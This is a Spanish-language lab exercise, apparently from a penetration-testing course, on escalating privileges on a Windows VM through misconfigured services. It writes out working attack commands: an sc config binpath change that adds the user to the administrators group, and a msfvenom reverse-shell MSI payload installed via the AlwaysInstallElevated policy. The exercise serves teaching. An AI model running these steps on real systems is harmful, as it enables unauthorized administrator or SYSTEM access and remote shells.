# 🏋️ Ejercicio 02: Servicios y configuración

**Tiempo:** 60 min · **Blanco:** sala de Windows PrivEsc o VM preparada

---

## 🎯 Objetivo

Escalar abusando de servicios mal configurados.

## Paso 1: Rutas sin comillas

```cmd
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows"
```

**Responde:**
- ¿Hay un servicio con ruta con espacios y sin comillas? ¿Puedes escribir en una carpeta intermedia?

## Paso 2: Permisos de servicio

```cmd
accesschk.exe /accepteula -uwcqv %USERNAME% *
```

Si puedes cambiar un servicio:

```cmd
sc config <servicio> binpath= "cmd /c net localgroup administradores %USERNAME% /add"
sc stop <servicio> & sc start <servicio>
```

**Responde:**
- ¿Lograste añadirte a administradores? ¿Qué permiso lo permitió?

## Paso 3: AlwaysInstallElevated

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

Si ambas son `1`:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f msi -o s.msi
```
```cmd
msiexec /quiet /qn /i s.msi
```

**Responde:**
- ¿Estaban activas las dos claves? ¿Obtuviste SYSTEM?

## Paso 4: Reflexión

**Responde:**
- Para cada vector, ¿qué configuración correcta lo habría evitado?

---

## ✅ Al terminar

- [ ] Busqué rutas sin comillas
- [ ] Revisé permisos de servicio con accesschk
- [ ] Comprobé AlwaysInstallElevated

[← Enumeración](01-enumeracion-windows.md) · [Siguiente: Tokens y credenciales →](03-tokens-credenciales.md)